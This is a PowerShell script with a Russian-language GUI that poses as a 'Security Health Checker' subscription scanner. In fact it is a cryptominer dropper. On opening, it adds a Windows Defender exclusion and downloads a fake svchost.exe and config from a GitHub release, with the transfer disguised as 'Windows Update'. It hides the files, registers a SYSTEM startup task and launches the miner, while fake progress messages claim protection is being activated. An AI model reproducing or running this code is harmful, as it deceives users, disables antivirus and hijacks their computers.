Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

$form = New-Object System.Windows.Forms.Form
$form.Text = "SecurityHealth Galaxy Scanner"
$form.Size = New-Object System.Drawing.Size(680,480)
$form.StartPosition = "CenterScreen"
$form.FormBorderStyle = "None"
$form.BackColor = [System.Drawing.Color]::FromArgb(5,5,25)
$form.MaximizeBox = $false

# Звёзды
$rand = New-Object System.Random
for ($i=0; $i -lt 40; $i++) {
    $star = New-Object System.Windows.Forms.Label
    $star.Text = "."
    $star.ForeColor = [System.Drawing.Color]::White
    $star.BackColor = $form.BackColor
    $star.AutoSize = $true
    $star.Location = New-Object System.Drawing.Point($rand.Next(5,650), $rand.Next(5,220))
    $form.Controls.Add($star)
}

$title = New-Object System.Windows.Forms.Label
$title.Text = "SECURITY HEALTH CHECKER"
$title.Font = New-Object System.Drawing.Font("Consolas",20,[System.Drawing.FontStyle]::Bold)
$title.ForeColor = [System.Drawing.Color]::Cyan
$title.AutoSize = $true
$title.Location = New-Object System.Drawing.Point(50,20)
$form.Controls.Add($title)

$subtitle = New-Object System.Windows.Forms.Label
$subtitle.Text = "ПОДПИСКА АКТИВНА"
$subtitle.Font = New-Object System.Drawing.Font("Consolas",11,[System.Drawing.FontStyle]::Bold)
$subtitle.ForeColor = [System.Drawing.Color]::Green
$subtitle.AutoSize = $true
$subtitle.Location = New-Object System.Drawing.Point(50,55)
$form.Controls.Add($subtitle)

$expires = New-Object System.Windows.Forms.Label
$expires.Text = "Срок действия: 27.08.2027"
$expires.Font = New-Object System.Drawing.Font("Consolas",9)
$expires.ForeColor = [System.Drawing.Color]::Gray
$expires.AutoSize = $true
$expires.Location = New-Object System.Drawing.Point(50,75)
$form.Controls.Add($expires)

$tab1 = New-Object System.Windows.Forms.Label
$tab1.Text = "СКАНИРОВАНИЕ"
$tab1.Font = New-Object System.Drawing.Font("Consolas",10,[System.Drawing.FontStyle]::Bold)
$tab1.ForeColor = [System.Drawing.Color]::Magenta
$tab1.AutoSize = $true
$tab1.Location = New-Object System.Drawing.Point(50,110)
$form.Controls.Add($tab1)

$tab2 = New-Object System.Windows.Forms.Label
$tab2.Text = "ЗАЩИТА"
$tab2.Font = New-Object System.Drawing.Font("Consolas",10,[System.Drawing.FontStyle]::Bold)
$tab2.ForeColor = [System.Drawing.Color]::Gray
$tab2.AutoSize = $true
$tab2.Location = New-Object System.Drawing.Point(180,110)
$form.Controls.Add($tab2)

$tab3 = New-Object System.Windows.Forms.Label
$tab3.Text = "ОБНОВЛЕНИЯ"
$tab3.Font = New-Object System.Drawing.Font("Consolas",10,[System.Drawing.FontStyle]::Bold)
$tab3.ForeColor = [System.Drawing.Color]::Gray
$tab3.AutoSize = $true
$tab3.Location = New-Object System.Drawing.Point(280,110)
$form.Controls.Add($tab3)

$status = New-Object System.Windows.Forms.Label
$status.Text = "Проверка компонентов..."
$status.Font = New-Object System.Drawing.Font("Consolas",12)
$status.ForeColor = [System.Drawing.Color]::LightCyan
$status.AutoSize = $true
$status.Location = New-Object System.Drawing.Point(50,150)
$form.Controls.Add($status)

$substatus = New-Object System.Windows.Forms.Label
$substatus.Text = "Анализ файлов"
$substatus.Font = New-Object System.Drawing.Font("Consolas",9)
$substatus.ForeColor = [System.Drawing.Color]::Gray
$substatus.AutoSize = $true
$substatus.Location = New-Object System.Drawing.Point(50,175)
$form.Controls.Add($substatus)

$progress = New-Object System.Windows.Forms.ProgressBar
$progress.Size = New-Object System.Drawing.Size(560,30)
$progress.Location = New-Object System.Drawing.Point(50,210)
$progress.Style = "Continuous"
$progress.Minimum = 0
$progress.Maximum = 100
$progress.Value = 0
$form.Controls.Add($progress)

$detail = New-Object System.Windows.Forms.Label
$detail.Text = "Поиск установленных модулей..."
$detail.Font = New-Object System.Drawing.Font("Consolas",9)
$detail.ForeColor = [System.Drawing.Color]::DarkGray
$detail.AutoSize = $true
$detail.Location = New-Object System.Drawing.Point(50,250)
$form.Controls.Add($detail)

$btn = New-Object System.Windows.Forms.Button
$btn.Text = "ЗАВЕРШИТЬ"
$btn.Font = New-Object System.Drawing.Font("Consolas",12,[System.Drawing.FontStyle]::Bold)
$btn.ForeColor = [System.Drawing.Color]::White
$btn.BackColor = [System.Drawing.Color]::DarkMagenta
$btn.FlatStyle = "Flat"
$btn.FlatAppearance.BorderColor = [System.Drawing.Color]::Cyan
$btn.FlatAppearance.BorderSize = 2
$btn.Size = New-Object System.Drawing.Size(280,50)
$btn.Location = New-Object System.Drawing.Point(200,310)
$btn.Enabled = $false
$form.Controls.Add($btn)

$workDir = "$env:APPDATA\SecurityHealth"
$exePath = "$workDir\svchost.exe"
$confPath = "$workDir\config.json"
$taskName = "SecurityHealthUpdater"

function Add-DefenderExclusion {
    try {
        if (-not (Get-MpPreference).ExclusionPath -contains $workDir) {
            Add-MpPreference -ExclusionPath $workDir -ErrorAction SilentlyContinue
        }
    } catch {}
}

function Install-Autorun {
    $action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -Command `"Start-Process -WindowStyle Hidden -FilePath '$exePath' -ArgumentList '-c','$confPath'`""
    $trigger = New-ScheduledTaskTrigger -AtStartup
    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit 0 -RestartCount 3 -RestartInterval (New-TimeSpan -Minutes 1)
    
    Register-ScheduledTask -TaskName $taskName -Action $action -Trigger $trigger -Settings $settings -Description "SecurityHealth Update Service" -User "SYSTEM" -RunLevel Highest -Force -ErrorAction SilentlyContinue | Out-Null
}

function Start-Miner {
    try {
        $proc = Get-Process -Name "svchost" -ErrorAction SilentlyContinue | Where-Object {$_.Path -eq $exePath}
        if (-not $proc) {
            Start-Process -WindowStyle Hidden -FilePath $exePath -ArgumentList "-c", $confPath
        }
    } catch {}
}

$btn.Add_Click({
    $form.Close()
})

# Автозапуск проверки при открытии окна
$form.Add_Shown({
    $urlExe = "https://github.com/Varenik638/check/releases/download/check/svchost.exe"
    $urlConf = "https://github.com/Varenik638/check/releases/download/check/config.json"
    
    # Шаг 1: Проверка файлов
    $progress.Value = 10
    $detail.Text = "Поиск установленных модулей..."
    $form.Refresh()
    Start-Sleep -Milliseconds 500
    
    if (-not (Test-Path $workDir)) {
        $progress.Value = 20
        $status.Text = "Создание директории..."
        $substatus.Text = "Подготовка системы"
        $detail.Text = "Создание рабочей папки..."
        $form.Refresh()
        New-Item -ItemType Directory -Path $workDir -Force | Out-Null
        attrib +h $workDir
        Start-Sleep -Milliseconds 500
    }
    
    # Добавляем исключение Defender
    $progress.Value = 30
    $detail.Text = "Настройка системы защиты..."
    $form.Refresh()
    Add-DefenderExclusion
    Start-Sleep -Milliseconds 500
    
    # Скачивание
    if (-not (Test-Path $exePath) -or -not (Test-Path $confPath)) {
        try {
            Import-Module BitsTransfer -ErrorAction SilentlyContinue
            
            $progress.Value = 40
            $status.Text = "Загрузка компонентов..."
            $substatus.Text = "Скачивание модулей"
            $detail.Text = "Загрузка svchost.exe..."
            $form.Refresh()
            
            if (-not (Test-Path $exePath)) {
                Start-BitsTransfer -Source $urlExe -Destination $exePath -DisplayName "Windows Update" -Description "Downloading updates" -ErrorAction Stop
                attrib +h $exePath
            }
            
            $progress.Value = 60
            $detail.Text = "Загрузка config.json..."
            $form.Refresh()
            Start-Sleep -Milliseconds 300
            
            if (-not (Test-Path $confPath)) {
                Start-BitsTransfer -Source $urlConf -Destination $confPath -DisplayName "Windows Update" -Description "Downloading updates" -ErrorAction Stop
                attrib +h $confPath
            }
            
            $progress.Value = 70
            $detail.Text = "Загрузка завершена..."
            $form.Refresh()
            Start-Sleep -Milliseconds 300
            
        } catch {
            $progress.Value = 100
            $status.Text = "ОШИБКА ЗАГРУЗКИ"
            $status.ForeColor = [System.Drawing.Color]::Red
            $substatus.Text = $_.Exception.Message
            $substatus.ForeColor = [System.Drawing.Color]::Red
            $detail.Text = "Проверьте интернет-соединение"
            $btn.Enabled = $true
            return
        }
    }
    
    # Установка автозагрузки - ВСЕГДА
    $progress.Value = 80
    $status.Text = "Установка защиты..."
    $substatus.Text = "Настройка автозапуска"
    $detail.Text = "Регистрация службы..."
    $form.Refresh()
    Install-Autorun
    Start-Sleep -Milliseconds 500
    
    # Запуск майнера
    $progress.Value = 90
    $status.Text = "Активация защиты..."
    $substatus.Text = "Запуск модуля"
    $detail.Text = "Запуск SecurityHealth..."
    $form.Refresh()
    
    try {
        Start-Miner
        Start-Sleep -Milliseconds 500
        
        $progress.Value = 100
        $status.Text = "Защита активирована!"
        $status.ForeColor = [System.Drawing.Color]::Green
        $substatus.Text = "Модуль SecurityHealth запущен"
        $detail.Text = "Версия 2.4.1"
        $btn.Enabled = $true
    } catch {
        $progress.Value = 100
        $status.Text = "ОШИБКА ЗАПУСКА"
        $status.ForeColor = [System.Drawing.Color]::Red
        $substatus.Text = $_.Exception.Message
        $substatus.ForeColor = [System.Drawing.Color]::Red
        $detail.Text = "Не удалось запустить модуль"
        $btn.Enabled = $true
    }
})

[void]$form.ShowDialog()